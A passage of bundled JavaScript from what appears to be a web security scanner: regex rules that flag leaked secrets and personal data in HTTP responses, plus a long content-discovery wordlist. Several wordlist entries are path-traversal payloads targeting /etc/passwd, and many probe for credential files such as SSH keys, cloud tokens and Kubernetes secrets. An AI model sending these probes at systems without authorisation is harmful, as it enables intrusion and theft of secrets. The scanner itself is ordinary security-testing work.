  { id: "iban", name: "IBAN bank account", re: /\b[A-Z]{2}\d{2}(?:[ ]?[A-Z0-9]){11,30}\b/, severity: Severity.MEDIUM, validate: validIBAN },
  { id: "bank-account", name: "Bank account reference", re: /\b(?:ag[eê]ncia|agency|branch|conta(?:[_ ]?(?:corrente|banc[aá]ria))?|account[_ ]?number)\s*[:#=-]\s*\d[\d .-]{3,25}\d\b/i, severity: Severity.INFO, keywords: ["conta", "account", "agency", "branch", "ag\xEAncia"] },
  { id: "sensitive-file", name: "Sensitive file reference", re: /(?:\/|\b)(?:[\w.-]+\/){0,5}(?:\.env(?:\.[\w-]+)?|wp-config\.php|config\.(?:json|ya?ml|ini|php)|(?:backup|dump)[\w.-]*\.(?:zip|tar|gz|sql|bak)|\.git\/config|id_rsa|\.npmrc|\.pypirc)\b/i, severity: Severity.INFO, keywords: [".env", "config", "backup", "dump", ".git", "id_rsa", ".npmrc", ".pypirc"] },
  { id: "sensitive-directory", name: "Sensitive directory reference", re: /\/(?:admin|backup|private|internal|debug|config)(?:\/[A-Za-z0-9._-]+){0,5}\/?/i, severity: Severity.INFO },
  { id: "html-comment", name: "Sensitive HTML comment", re: /<!--[\s\S]{0,200}?(?:TODO|FIXME|password|secret|api[_-]?key|internal|staging)[\s\S]{0,200}?-->/i, severity: Severity.INFO, keywords: ["<!--"] },
  { id: "code-comment", name: "Sensitive code comment", re: /(?:\/\/|\/\*)[^\r\n]{0,160}(?:TODO|FIXME|password|secret|api[_-]?key|internal)[^\r\n]{0,160}/i, severity: Severity.INFO },
  // ---- PII
  { id: "email", name: "E-mail address", re: /[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}/, severity: Severity.INFO },
  { id: "credit-card", name: "Credit card number candidate", re: /\b(?:4\d{3}(?:[ -]?\d){9,15}|5[1-5]\d{2}(?:[ -]?\d){12}|3[47]\d{2}(?:[ -]?\d){11}|6(?:011|5\d{2})(?:[ -]?\d){12})\b/, severity: Severity.MEDIUM, validate: luhn },
  { id: "cpf", name: "Brazilian CPF", re: /\b\d{3}\.?\d{3}\.?\d{3}-?\d{2}\b/, severity: Severity.MEDIUM, validate: validCPF },
  { id: "cnpj", name: "Brazilian CNPJ", re: /\b\d{2}\.?\d{3}\.?\d{3}\/?\d{4}-?\d{2}\b/, severity: Severity.LOW, validate: validCNPJ },
  { id: "br-phone", name: "Brazilian phone number", re: /\b(?:\+55\s?)?\(?\d{2}\)?\s?9?\d{4}-?\d{4}\b/, severity: Severity.INFO }
];
function literalCodeBlock(value) {
  const longestRun = Math.max(2, ...[...value.matchAll(/`+/g)].map((match) => match[0].length));
  const fence = "`".repeat(longestRun + 1);
  return `${fence}
${value}
${fence}`;
}
function scanSensitiveBody(body, requestID, host) {
  const findings = [];
  const sample = body.slice(0, 5e6);
  const lowerSample = sample.toLowerCase();
  for (const rule of RULES) {
    if (rule.keywords && !rule.keywords.some((keyword) => lowerSample.includes(keyword.toLowerCase()))) continue;
    let re;
    try {
      re = new RegExp(rule.re.source, rule.re.flags.includes("i") ? "gi" : "g");
    } catch {
      continue;
    }
    const seen = /* @__PURE__ */ new Set();
    let m;
    let count = 0;
    let examined = 0;
    while ((m = re.exec(sample)) !== null && count < 50 && examined++ < 2e3) {
      const match = m[0];
      if (rule.id === "code-comment" && sample[m.index - 1] === ":") continue;
      if (rule.id === "email" && /[a-z][a-z0-9+.-]*:\/\/[^\s"'<>]*$/i.test(sample.slice(Math.max(0, m.index - 120), m.index))) continue;
      if (rule.validate && !rule.validate(match)) continue;
      if (seen.has(match)) continue;
      seen.add(match);
      count++;
    }
    if (seen.size === 0) continue;
    const samples = Array.from(seen).slice(0, 3);
    findings.push({
      name: `${rule.name} disclosed in response`,
      description: `The response body contains ${seen.size} match(es) for **${rule.name}** (rule \`${rule.id}\`).

**Sample(s):**
${literalCodeBlock(samples.join("\n"))}

Review whether this data should be exposed to clients.`,
      severity: rule.severity,
      correlation: { requestID, locations: [] }
    });
  }
  if (host) {
    const normalizedHost = host.toLowerCase();
    const subdomains = /* @__PURE__ */ new Set();
    const fqdn = /\b(?:[a-z0-9][a-z0-9-]{0,62}\.)+[a-z]{2,}\b/gi;
    let match;
    while ((match = fqdn.exec(sample)) !== null && subdomains.size < 20) {
      const name = match[0].toLowerCase();
      if (name.endsWith(`.${normalizedHost}`)) subdomains.add(name);
    }
    if (subdomains.size) findings.push({
      name: "Subdomain reference in response",
      description: `The response references ${subdomains.size} subdomain(s) of ${normalizedHost}. This is an attack-surface signal, not proof the hosts are in scope or vulnerable.

**Sample(s):**
\`\`\`
${[...subdomains].slice(0, 3).join("\n")}
\`\`\``,
      severity: Severity.INFO,
      correlation: { requestID, locations: [] }
    });
  }
  return findings;
}
var sensitive_discoverer_default = defineCheck(({ step }) => {
  step("scan", (state, context) => {
    const body = context.target.response?.getBody()?.toText();
    if (!body) return done({ state });
    return done({ findings: scanSensitiveBody(body, context.target.request.getId(), context.target.request.getHost()), state });
  });
  return {
    metadata: {
      id: "sensitive-discoverer",
      name: "Sensitive Data Discoverer (regex)",
      description: "Passive regex engine for all in-scope HTTP response bodies regardless of file extension or Content-Type; detects credentials, SQL errors, banners and PII with contextual validation",
      type: "passive",
      tags: [Tags.SECRET, Tags.SENSITIVE_DATA, Tags.PII, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.CRITICAL, Severity.HIGH, Severity.MEDIUM, Severity.LOW, Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    initState: () => ({})
  };
});

// packages/backend/src/checks/content-discovery/wordlist.ts
var WORDLIST = [
  ".git/HEAD",
  ".git/config",
  ".svn/entries",
  ".env",
  ".env.local",
  ".env.production",
  ".htaccess",
  ".htpasswd",
  "web.config",
  "config.php",
  "config.php.bak",
  "wp-config.php",
  "wp-config.php.bak",
  "backup.zip",
  "backup.sql",
  "database.sql",
  "db.sql",
  "dump.sql",
  "admin",
  "admin/",
  "administrator",
  "login",
  "dashboard",
  "phpmyadmin",
  "pma",
  "adminer.php",
  "server-status",
  "server-info",
  "actuator",
  "actuator/env",
  "actuator/health",
  "swagger.json",
  "swagger-ui.html",
  "api-docs",
  "v2/api-docs",
  "openapi.json",
  "graphql",
  "graphiql",
  "robots.txt",
  "sitemap.xml",
  "crossdomain.xml",
  ".well-known/security.txt",
  "phpinfo.php",
  "info.php",
  "test.php",
  "debug",
  "console",
  ".DS_Store",
  "package.json",
  "composer.json",
  "Dockerfile",
  "docker-compose.yml",
  ".aws/credentials",
  "id_rsa",
  "backup",
  "backups",
  "old",
  "tmp",
  "temp",
  "uploads",
  "files",
  "logs",
  "error_log",
  "access_log",
  "config",
  "conf",
  "settings.py",
  "application.properties",
  ".npmrc",
  "yarn.lock",
  "package-lock.json",
  "credentials.json",
  "secrets.json",
  ".git-credentials",
  "cgi-bin",
  "images",
  "includes",
  "modules",
  "templates",
  "cache",
  "media",
  "js",
  "language",
  "search",
  "wp-content",
  "scripts",
  "css",
  "plugins",
  "components",
  "installation",
  "wp-admin",
  "bin",
  "user",
  "libraries",
  "themes",
  "wp-includes",
  "xmlrpc",
  "forum",
  "stats",
  "contact",
  "misc",
  "test",
  "comment",
  "profiles",
  "node",
  "reply",
  "logout",
  "add",
  "register",
  "password",
  "include",
  "download",
  "objects",
  "dyn",
  "img",
  "tag",
  "sites",
  "feed",
  "category",
  "blog",
  "install",
  "trackback",
  "aspnet_client",
  "inc",
  "lib",
  "data",
  "comments",
  "_private",
  "help",
  "catalog",
  "page",
  "editor",
  "news",
  "Templates",
  "flash",
  "en",
  "downloads",
  "go",
  "forums",
  "members",
  "mambots",
  "docs",
  "api",
  "checkout",
  "content",
  "Scripts",
  "newsletter",
  "assets",
  "shop",
  "pub",
  "styles",
  "upload",
  "_notes",
  "error",
  "database",
  "ads",
  "private",
  "engine",
  "template",
  "customer",
  "archives",
  "app",
  "rss",
  "author",
  "tools",
  "pdf",
  "ajax",
  "classes",
  "report",
  "vb",
  "store",
  "var",
  "Admin",
  "skin",
  "db",
  "_vti_cnf",
  "banners",
  "_vti_log",
  "de",
  "common",
  "secure",
  "_vti_pvt",
  "updates",
  "gallery",
  "email",
  "tags",
  "cgi",
  "pages",
  "fr",
  "about",
  "dev",
  "links",
  "mail",
  "home",
  "cart",
  "users",
  "App_Code",
  "archive",
  "video",
  "App_Data",
  "downloader",
  "xml",
  "javascript",
  "plus",
  "php",
  "pkginfo",
  "review",
  "account",
  "html",
  "graphics",
  "cms",
  "_vti_bin",
  "_vti_txt",
  "support",
  "catalogsearch",
  "_mm",
  "display",
  "site",
  "languages",
  "webalizer",
  "static",
  "_baks",
  "member",
  "Login",
  "Search",
  "wishlist",
  "style",
  "RecoverPassword",
  "print",
  "resources",
  "info",
  "2010",
  "contributor",
  "forms",
  "errors",
  "bitrix",
  "lang",
  "export",
  "products",
  "system",
  "admincp",
  "demo",
  "modcp",
  "es",
  "i",
  "MMWIP",
  "swf",
  "Connections",
  "component",
  "plesk-stat",
  "404",
  "Images",
  "sitemap",
  "skins",
  "Library",
  "templates_c",
  "blocks",
  "chat",
  "log",
  "cp",
  "awstats",
  "templets",
  "manager",
  "photos",
  "customavatars",
  "ru",
  "it",
  "mobile",
  "new",
  "script",
  "2009",
  "articles",
  "public",
  "calendar",
  "contacts",
  "a",
  "product_compare",
  "clientscript",
  "library",
  "poll",
  "upgrade",
  "2011",
  "libs",
  "class",
  "videos",
  "banner",
  "stat",
  "typo3",
  "attachments",
  "services",
  "image",
  "doc",
  "cpstyles",
  "web",
  "beta",
  "favorites",
  "core",
  "product",
  "control",
  "aggregator",
  "sendfriend",
  "fileadmin",
  "profile",
  "c",
  "App_Themes",
  "controls",
  "documents",
  "index",
  "pics",
  "nl",
  "2008",
  "typo3conf",
  "extras",
  "Bin",
  "bbs",
  "view",
  "order",
  "z",
  "events",
  "usage",
  "personal",
  "clients",
  "cron",
  "auth",
  "vp",
  "internal",
  "js-lib",
  "community",
  "cert",
  "_fpclass",
  "adm",
  "Flash",
  "reports",
  "feeds",
  "newposts",
  "apps",
  "m",
  "fonts",
  "fckeditor",
  "main",
  "taxonomy",
  "_borders",
  "uc_client",
  "contrib",
  "manage",
  "wiki",
  "t3lib",
  "t",
  "wap",
  "captcha",
  "SpryAssets",
  "service",
  "magento",
  "directory",
  "mails",
  "partners",
  "date",
  "ad",
  "audio",
  "pt",
  "webmail",
  "_themes",
  "2007",
  "picture_library",
  "_backup",
  "typo3temp",
  "phpMyAdmin",
  "survey",
  "FCKeditor",
  "translations",
  "intranet",
  "source",
  "ext",
  "pl",
  "s",
  "_temp",
  "portal",
  "import",
  "_derived",
  "generator",
  "webstat",
  "Install",
  "javascripts",
  "redirect",
  "statshistory",
  "uc_server",
  "games",
  "wordpress",
  "panel",
  "uk",
  "htmlarea",
  "f",
  "link",
  "partner",
  "stylesheets",
  "blogs",
  "book",
  "cgi-local",
  "design",
  "cs",
  "3rdparty",
  "Controls",
  "dbboon",
  "counter",
  "menu",
  "manual",
  "feedback",
  "QSC",
  "_mygallery",
  "_tempalbums",
  "_tmpfileop",
  "mt",
  "testing",
  "out",
  "WEB-INF",
  "faq",
  "App_Browsers",
  "administration",
  "ftp",
  "ar",
  "board",
  "etc",
  "sql",
  "CSS",
  "_overlay",
  "staff",
  "e",
  "wp-trackback",
  "ja",
  "payment",
  "webstats",
  "hr",
  "wp",
  "month",
  "recommend",
  "week",
  "customize",
  "jobs",
  "d",
  "sv",
  "guestbook",
  "Config",
  "ebay",
  "company",
  "Components",
  "icons",
  "wp-feed",
  "shared",
  "r",
  "Resources",
  "w",
  "DesktopModules",
  "functions",
  "reviews",
  "my",
  "1",
  "ca",
  "preview",
  "tracker",
  "httpd",
  "no",
  "j",
  "music",
  "shopping",
  "wp-comments",
  "logos",
  "ipdata",
  "wget",
  "lists",
  "photo",
  "ro",
  "java",
  "fi",
  "p",
  "article",
  "goto",
  "emails",
  "imgs",
  "bg",
  "form",
  "tr",
  "_admin",
  "informer",
  "pic",
  "facebook",
  "layout",
  "maps",
  "promo",
  "registration",
  "9",
  "newsletters",
  "7",
  "5",
  "payments",
  "snippets",
  "el",
  "2",
  "affiliates",
  "kernel",
  "pdfs",
  "pictures",
  "projects",
  "Themes",
  "3",
  "_db_backups",
  "affiliate",
  "mchat",
  "id",
  "Providers",
  "gfx",
  "ko",
  "openx",
  "da",
  "map",
  "ioncube",
  "privacy",
  "8",
  "tpl",
  "upcoming",
  "code",
  "avatars",
  "ssl",
  "dh_",
  "global",
  "___graphql",
  "__/firebase/init.js",
  "__/firebase/init.json",
  "__clockwork/latest",
  "__debug__/",
  "__nuxt__/",
  "__pycache__/",
  "__swagger__/",
  "_/",
  "_admin/aardvark",
  "_admin/log",
  "_admin/metrics",
  "_admin/statistics",
  "_admin/v1/databases",
  "_admin/v1/health",
  "_admin/v1/nodes",
  "_admin/v1/sessions",
  "_admin/v1/settings",
  "_admin/v1/users",
  "_analyze",
  "_api/cluster/health",
  "_api/collection",
  "_api/database",
  "_api/engine",
  "_api/user",
  "_api/version",
  "_apis/build/builds",
  "_apis/build/definitions",
  "_apis/connectionData",
  "_apis/distributedtask/pools",
  "_apis/git/repositories",
  "_apis/graph/groups",
  "_apis/graph/users",
  "_apis/pipelines",
  "_apis/projects",
  "_apis/release/definitions",
  "_apis/release/releases",
  "_apis/serviceendpoint/endpoints",
  "_buildManifest.js",
  "_bulk",
  "_cat/allocation",
  "_cat/health",
  "_cat/indices",
  "_cat/master",
  "_cat/nodes",
  "_cat/plugins",
  "_cat/shards",
  "_cat/templates",
  "_cat/thread_pool",
  "_cluster/health",
  "_cluster/stats",
  "_count",
  "_dashboards/api/status",
  "_db/_system/_admin/aardvark/index.html",
  "_debug",
  "_debug_toolbar",
  "_debugbar",
  "_debugbar/assets/javascript",
  "_debugbar/assets/stylesheets",
  "_debugbar/open",
  "_debugbar/open?max=20&offset=0",
  "_field_caps",
  "_ignition/execute-solution",
  "_ignition/health-check",
  "_ignition/share-report",
  "_ilm/policy",
  "_ingest/pipeline",
  "_license",
  "_mapping",
  "_next/data/",
  "_next/static/development/_buildManifest.js",
  "_next/static/development/_ssgManifest.js",
  "_nitro/openapi.json",
  "_nodes",
  "_nodes/stats",
  "_payload.json",
  "_profiler",
  "_profiler/",
  "_profiler/empty/search/results?limit=10",
  "_profiler/phpinfo",
  "_profiler/phpinfo.php",
  "_remote/info",
  "_search",
  "_security/",
  "_snapshot/",
  "_ssgManifest.js",
  "_stats",
  "_status",
  "_status/diagnostics/local",
  "_status/gossip",
  "_status/nodes",
  "_status/stores",
  "_status/vars",
  "_swagger_/",
  "_template/",
  "_vscode/",
  "_wdt/",
  "_worker.js",
  "_xpack",
  "_xpack/security",
  "-/health",
  "-/healthy",
  "-/liveness",
  "-/readiness",
  "-/ready",
  "-/whoami",
  "?query=SHOW+DATABASES",
  "?query=SHOW+TABLES",
  "?rest_route=/wp/v2/users",
  "?wsdl",
  "..;/examples/jsp/index.html",
  "..;/examples/servlets/index.html",
  "..;/examples/websocket/index.xhtml",
  "..;/manager/html",
  "..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd%23foo/development",
  "..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd",
  "..%5c..%5c..%5c..%5c..%5c..%5c..%5cetc/passwd",
  "./../../../../../../../../../../etc/passwd",
  ".%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/var/www/html/index.html",
  ".appveyor.yml",
  ".auth/me",
  ".aws/config",
  ".aws/credentials.gpg",
  ".azure-pipelines.yml",
  ".azure/accessTokens.json",
  ".azure/azureProfile.json",
  ".babelrc",
  ".boto",
  ".buildkite/pipeline.yml",
  ".cache/huggingface/token",
  ".cargo/credentials",
  ".cargo/credentials.toml",
  ".chef/config.rb",
  ".circleci/config.yml",
  ".composer-auth.json",
  ".config/filezilla/filezilla.xml",
  ".config/filezilla/recentservers.xml",
  ".config/gcloud/access_tokens.db",
  ".config/gcloud/application_default_credentials.json",
  ".config/gcloud/configurations/config_default",
  ".config/gcloud/credentials.db",
  ".dbeaver/credentials-config.json",
  ".devcontainer/devcontainer.json",
  ".docker/config.json",
  ".dockercfg",
  ".drone.yml",
  ".dvc/config",
  ".editorconfig",
  ".env_sample",
  ".env.backup",
  ".env.bak",
  ".env.config",
  ".env.dev",
  ".env.development.local",
  ".env.live",
  ".env.old",
  ".env.prod",
  ".env.prod.local",
  ".env.production.local",
  ".env.save",
  ".env.staging",
  ".env.testing",
  ".envrc",
  ".eslintrc",
  ".eslintrc.js",
  ".eslintrc.json",
  ".firebaserc",
  ".ftpconfig",
  ".git/",
  ".git/index",
  ".git/logs/HEAD",
  ".gitconfig",
  ".github/CODEOWNERS",
  ".github/dependabot.yml",
  ".github/FUNDING.yml",
  ".github/renovate.json",
  ".github/workflows/",
  ".github/workflows/build.yml",
  ".github/workflows/ci.yml",
  ".github/workflows/coverage.yml",
  ".github/workflows/deploy.yml",
  ".github/workflows/docker.yml",
  ".github/workflows/lint.yml",
  ".github/workflows/main.yml",
  ".github/workflows/pr.yml",
  ".github/workflows/publish.yml",
  ".github/workflows/push.yml",
  ".github/workflows/release.yml",
  ".github/workflows/snyk.yml",
  ".github/workflows/test.yml",
  ".github/workflows/tests.yml",
  ".gitignore",
  ".gitlab-ci.yml",
  ".gitpod.yml",
  ".hg/",
  ".hg/hgrc",
  ".idea",
  ".idea/dataSources.xml",
  ".idea/deployment.xml",
  ".idea/misc.xml",
  ".idea/modules.xml",
  ".idea/workspace.xml",
  ".infisical.json",
  ".kube/config",
  ".minikube/",
  ".mise.toml",
  ".mongorc.js",
  ".msmtprc",
  ".my.cnf",
  ".netrc",
  ".next/routes-manifest.json",
  ".node-version",
  ".nvmrc",
  ".op/config",
  ".passwd-s3fs",
  ".pgpass",
  ".pomerium",
  ".pomerium/api/v1/login",
  ".pomerium/jwt",
  ".pomerium/sign_in",
  ".pomerium/user",
  ".postman/",
  ".prettierrc",
  ".prettierrc.json",
  ".pulumi/stacks/",
  ".python-version",
  ".ruby-version",
  ".s3cfg",
  ".s3ql/authinfo2",
  ".semgrep.yml",
  ".settings/rules.json?auth=FIREBASE_SECRET",
  ".shodan/api_key",
  ".sops.yaml",
  ".ssh/authorized_keys",
  ".ssh/authorized_keys2",
  ".ssh/config",
  ".ssh/id_dsa",
  ".ssh/id_rsa",
  ".ssh/id_rsa.pub",
  ".ssh/known_hosts",
  ".ssh/known_hosts.old",
  ".supabase/",
  ".svn/",
  ".svn/wc.db",
  ".terraform.lock.hcl",
  ".terraform.rc",
  ".terraform/terraform.tfstate",
  ".tool-versions",
  ".travis.yml",
  ".vault-token",
  ".vscode/",
  ".vscode/settings.json",
  ".well-known/ai-plugin.json",
  ".well-known/apple-app-site-association",
  ".well-known/assetlinks.json",
  ".well-known/envoy",
  ".well-known/host-meta",
  ".well-known/host-meta.json",
  ".well-known/jwks.json",
  ".well-known/matrix/client",
  ".well-known/matrix/server",
  ".well-known/mcp.json",
  ".well-known/nodeinfo",
  ".well-known/oauth-authorization-server",
  ".well-known/okta-organization",
  ".well-known/openai-plugin.json",
  ".well-known/openid-configuration",
  ".well-known/pomerium",
  ".well-known/pomerium/jwks.json",
  ".well-known/traffic-advice",
  ".well-known/webfinger",
  ".wp-config.php.swp",
  "@debug",
  "@documentation",
  "@fs/",
  "@vite/client",
  "+CSCOE+/logon.html",
  "+CSCOT+/oem",
  "+CSCOT+/translation",
  "1.sql",
  "1password.env",
  "a/accounts/self",
  "a/b/%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc/passwd",
  "a/config/server/info",
  "a/config/server/version",
  "access.log",
  "accountz",
  "accstatz",
  "acls",
  "actuator/auditevents",
  "actuator/beans",
  "actuator/caches",
  "actuator/conditions",
  "actuator/configprops",
  "actuator/dump",
  "actuator/flyway",
  "actuator/gateway/routes",
  "actuator/heapdump",
  "actuator/httptrace",
  "actuator/info",
  "actuator/jolokia",
  "actuator/logfile",
  "actuator/loggers",
  "actuator/mappings",
  "actuator/metrics",
  "actuator/prometheus",
  "actuator/scheduledtasks",
  "actuator/sessions",
  "actuator/shutdown",
  "actuator/threaddump",
  "actuator/trace",
  "actuators/env",
  "actuators/health",
  "adfs/ls/",
  "admin-console/",
  "admin/../admin",
  "admin/.htpasswd",
  "admin//phpmyadmin/",
  "admin/alter",
  "admin/api-tokens",
  "admin/api.php",
  "admin/api.php?getAllQueries",
  "admin/api.php?status",
  "admin/api.php?summary",
  "admin/api/2024-01/graphql.json",
  "admin/api/v1/stats",
  "admin/config",
  "admin/config.json",
  "admin/connections.jsp",
  "admin/content-api/permissions",
  "admin/content-api/routes",
  "admin/error.log",
  "admin/export",
  "admin/gc",
  "admin/heap",
  "admin/heapdump",
  "admin/index.php",
  "admin/information",
  "admin/init",
  "admin/login",
  "admin/logs/index",
  "admin/metrics",
  "admin/permissions",
  "admin/plugins",
  "admin/pprof",
  "admin/queues",
  "admin/queues.jsp",
  "admin/ready",
  "admin/realms",
  "admin/roles",
  "admin/routes",
  "admin/schema",
  "admin/shutdown",
  "admin/stats",
  "admin/topics.jsp",
  "admin/transfer/tokens",
  "admin/users",
  "admin/v1/",
  "admin/v2/broker-stats/topics",
  "admin/v2/brokers",
  "admin/v2/clusters",
  "admin/v2/functions",
  "admin/v2/namespaces",
  "admin/v2/persistent",
  "admin/v2/tenants",
  "adminer/",
  "administrator/",
  "agent/invoke",
  "agent/playground/",
  "agents",
  "agents/summary/status",
  "airflow/",
  "airflow/api/v1/config",
  "airflow/api/v1/connections",
  "airflow/api/v1/dags",
  "airflow/api/v1/health",
  "airflow/api/v1/importErrors",
  "airflow/api/v1/pools",
  "airflow/api/v1/providers",
  "airflow/api/v1/variables",
  "airflow/api/v1/version",
  "akhq/api/",
  "alertmanager/",
  "alertmanager/api/v2/alerts",
  "alertmanager/api/v2/silences",
  "alertmanager/api/v2/status",
  "altair",
  "apc.php",
  "api_jsonrpc.php",
  "api/",
  "api/_preferences",
  "api/14/executions",
  "api/14/jobs",
  "api/14/metrics/healthcheck",
  "api/14/metrics/metrics",
  "api/14/projects",
  "api/14/storage/keys/",
  "api/14/system/acl/",
  "api/14/system/info",
  "api/14/tokens",
  "api/access",
  "api/admin/api-tokens",
  "api/admin/features",
  "api/admin/projects",
  "api/admin/settings",
  "api/admin/state/export",
  "api/admin/stats",
  "api/admins",
  "api/admins/auth-with-password",
  "api/alert",
  "api/alerts",
  "api/alerts/conditions",
  "api/analyzer",
  "api/apiKeys.list",
  "api/application",
  "api/application.wadl",
  "api/auth.config",
  "api/auth/csrf",
  "api/auth/login",
  "api/auth/providers",
  "api/auth/session",
  "api/auth/signin",
  "api/authentication/validate",
  "api/backups",
  "api/campaigns",
  "api/card",
  "api/case",
  "api/case/artifact",
  "api/case/task",
  "api/case/template",
  "api/catalog/entities",
  "api/ce/activity",
  "api/channels",
  "api/check",
  "api/client/features",
  "api/cluster",
  "api/cluster_conf",
  "api/collections",
  "api/collections.list",
  "api/components/search",
  "api/connect/local",
  "api/connections",
  "api/connector",
  "api/contacts",
  "api/dashboard",
  "api/dashboards",
  "api/dashboards/home",
  "api/data_sources",
  "api/database",
  "api/datasources",
  "api/dcim/devices/",
  "api/dcim/interfaces/",
  "api/dcim/racks/",
  "api/dcim/sites/",
  "api/definitions",
  "api/documents.list",
  "api/documents.search",
  "api/edges",
  "api/emails",
  "api/entrypoints",
  "api/events",
  "api/events/definitions",
  "api/exchanges",
  "api/extras/config-contexts/",
  "api/extras/scripts/",
  "api/extras/webhooks/",
  "api/forms",
  "api/get-applications",
  "api/get-organizations",
  "api/get-users",
  "api/globals",
  "api/graphql",
  "api/groups",
  "api/health/checks/alarms",
  "api/health/full",
  "api/health/minimal",
  "api/host",
  "api/http/middlewares",
  "api/http/routers",
  "api/http/services",
  "api/info",
  "api/ipam/ip-addresses/",
  "api/ipam/prefixes/",
  "api/ipam/vlans/",
  "api/issues/search",
  "api/job",
  "api/jsonws",
  "api/jsonws/invoke",
  "api/key",
  "api/logs",
  "api/logs/audit",
  "api/logs/cluster",
  "api/logs/requests",
  "api/method/frappe.auth.get_logged_user",
  "api/method/frappe.client.get_list",
  "api/method/login",
  "api/method/version",
  "api/monitor",
  "api/nodes",
  "api/organization",
  "api/organizations/current",
  "api/osd",
  "api/overview",
  "api/permissions",
  "api/plugins/installed",
  "api/pool",
  "api/projects/search",
  "api/ps",
  "api/qualitygates/list",
  "api/queries",
  "api/queries/search",
  "api/query_results",
  "api/queues",
  "api/rawdata",
  "api/resource/Activity Log",
  "api/resource/DocType",
  "api/resource/Error Log",
  "api/resource/User",
  "api/responder",
  "api/rgw/bucket",
  "api/rgw/user",
  "api/roles",
  "api/rpc/command/get-profile",
  "api/rpc/command/get-projects",
  "api/rpc/command/get-teams",
  "api/rules/search",
  "api/search/universal/relative",
  "api/secrets/secrets/",
  "api/segments",
  "api/server/version",
  "api/session/properties",
  "api/setting",
  "api/settings",
  "api/settings/organization",
  "api/settings/values",
  "api/shares.list",
  "api/show",
  "api/spec/swagger.json",
  "api/spec/swagger.yaml",
  "api/stat",
  "api/status",
  "api/status/",
  "api/streams",
  "api/summary",
  "api/swagger-resources",
  "api/swagger-resources/restservices/v2/api-docs",
  "api/swagger-ui.html",
  "api/swagger-ui/api-docs",
  "api/swagger.json",
  "api/swagger.yaml",
  "api/system",
  "api/system-configuration",
  "api/system/authentication/config",
  "api/system/cluster/nodes",
  "api/system/cluster/stats",
  "api/system/health",
  "api/system/indexer/cluster/health",
  "api/system/indexer/indices",
  "api/system/info",
  "api/system/inputs",
  "api/system/loggers",
  "api/system/metrics",
  "api/system/notifications",
  "api/system/permissions",
  "api/system/sessions",
  "api/system/status",
  "api/tags",
  "api/tap",
  "api/tcp/routers",
  "api/tcp/services",
  "api/team.info",
  "api/techdocs/",
  "api/telemetry",
  "api/tenancy/tenants/",
  "api/tenant",
  "api/tokens/search",
  "api/top",
  "api/trpc/",
  "api/tunnels",
  "api/user",
  "api/user/current",
  "api/users",
  "api/users-permissions/permissions",
  "api/users-permissions/roles",
  "api/users.list",
  "api/users/first-register",
  "api/users/me",
  "api/users/search",
  "api/users/self",
  "api/users/tokens/",
  "api/users/users/",
  "api/v0/alerts",
  "api/v0/cfgmgmt/nodes",
  "api/v0/compliance/reporting/nodes",
  "api/v0/compliance/reporting/stats/summary",
  "api/v0/devices",
  "api/v0/eventfeed",
  "api/v0/inventory",
  "api/v0/logs/eventlog",
  "api/v0/logs/syslog",
  "api/v0/ports",
  "api/v0/resources/sensors",
  "api/v0/services",
  "api/v0/system",
  "api/v0/telemetry/config",
  "api/v1/",
  "api/v1/accounts",
  "api/v1/admin/cron",
  "api/v1/admin/orgs",
  "api/v1/admin/repos",
  "api/v1/admin/users",
  "api/v1/applications",
  "api/v1/archived-workflows",
  "api/v1/buckets",
  "api/v1/channels.list",
  "api/v1/cluster-workflow-templates",
  "api/v1/configmaps",
  "api/v1/configs",
  "api/v1/cron-workflows",
  "api/v1/databases",
  "api/v1/deploy",
  "api/v1/directory",
  "api/v1/discovery",
  "api/v1/dns/nameservers",
  "api/v1/endpoints",
  "api/v1/event-sources",
  "api/v1/events",
  "api/v1/find/all",
  "api/v1/groups",
  "api/v1/info",
  "api/v1/integrations.list",
  "api/v1/licenses.get",
  "api/v1/logs/search",
  "api/v1/machine",
  "api/v1/me",
  "api/v1/meta/bases",
  "api/v1/meta/tables",
  "api/v1/namespace",
  "api/v1/namespaces/default/pods/attach",
  "api/v1/namespaces/default/pods/exec",
  "api/v1/namespaces/default/pods/log",
  "api/v1/namespaces/default/pods/portforward",
  "api/v1/namespaces/kube-public/configmaps",
  "api/v1/namespaces/kube-system/configmaps",
  "api/v1/namespaces/kube-system/secrets",
  "api/v1/nodeinfo",
  "api/v1/orgs",
  "api/v1/peers",
  "api/v1/permissions.listAll",
  "api/v1/persistentvolumes",
  "api/v1/pods",
  "api/v1/policies",
  "api/v1/preauthkey",
  "api/v1/projects",
  "api/v1/repos/search",
  "api/v1/repository",
  "api/v1/roles.list",
  "api/v1/routes",
  "api/v1/secrets",
  "api/v1/security/csrf_token/",
  "api/v1/security/keys",
  "api/v1/security/login",
  "api/v1/sensors",
  "api/v1/servers",
  "api/v1/servers/localhost",
  "api/v1/servers/localhost/config",
  "api/v1/servers/localhost/statistics",
  "api/v1/servers/localhost/zones",
  "api/v1/service-accounts",
  "api/v1/service/info",
  "api/v1/serviceaccounts",
  "api/v1/services",
  "api/v1/settings",
  "api/v1/settings.public",
  "api/v1/settings/api",
  "api/v1/setup-keys",
  "api/v1/statistics",
  "api/v1/status/active_queries",
  "api/v1/status/top_queries",
  "api/v1/superuser/organizations",
  "api/v1/superuser/users",
  "api/v1/swagger.json",
  "api/v1/swagger.yaml",
  "api/v1/teams",
  "api/v1/user",
  "api/v1/user/repos",
  "api/v1/users",
  "api/v1/users.list",
  "api/v1/users/me",
  "api/v1/users/me/settings/",
  "api/v1/users/search",
  "api/v1/version",
  "api/v1/workflow-templates",
  "api/v1/workspaces",
  "api/v1/workspaces/",
  "api/v2.0/audit-logs",
  "api/v2.0/configurations",
  "api/v2.0/health",
  "api/v2.0/projects",
  "api/v2.0/registries",
  "api/v2.0/replication/policies",
  "api/v2.0/repositories",
  "api/v2.0/robots",
  "api/v2.0/scanners",
  "api/v2.0/search",
  "api/v2.0/statistics",
  "api/v2.0/systeminfo",
  "api/v2.0/users",
  "api/v2/",
  "api/v2/activity_stream/",
  "api/v2/authorizations",
  "api/v2/buckets",
  "api/v2/buildinfo",
  "api/v2/config",
  "api/v2/config/",
  "api/v2/credentials/",
